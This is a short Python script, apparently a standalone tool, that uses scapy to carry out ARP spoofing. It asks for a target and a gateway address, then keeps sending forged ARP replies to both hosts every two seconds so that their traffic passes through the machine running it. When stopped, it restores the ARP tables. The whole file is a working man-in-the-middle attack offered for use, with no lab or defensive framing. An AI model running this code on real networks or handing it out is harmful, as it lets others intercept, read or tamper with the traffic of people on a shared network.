import scapy.all as scapy
import time

target_ip = input("enter the target ip")
gateway_ip = input("enter the gateway ip")

def spoofing(target_ip, spoofed_ip):
    packet = scapy.ARP(op=2, pdst=target_ip, hwdst=scapy.getmacbyip(target_ip), psrc=spoofed_ip)
    scapy.send(packet, verbose=False)

def restore(dst_ip, src_ip):
        packet = scapy.ARP(op=2, pdst=dst_ip, hwsrc=scapy.getmacbyip(src_ip), psrc=src_ip,hwdst=scapy.getmacbyip(dst_ip))
        scapy.send(packet, verbose=False)

try:
    while True:
        spoofing(target_ip, gateway_ip)
        spoofing(gateway_ip, target_ip)
        time.sleep(2)
except KeyboardInterrupt:
        restore(target_ip, gateway_ip)
        restore(gateway_ip, target_ip)
        print("Stopped ARP spoofing.")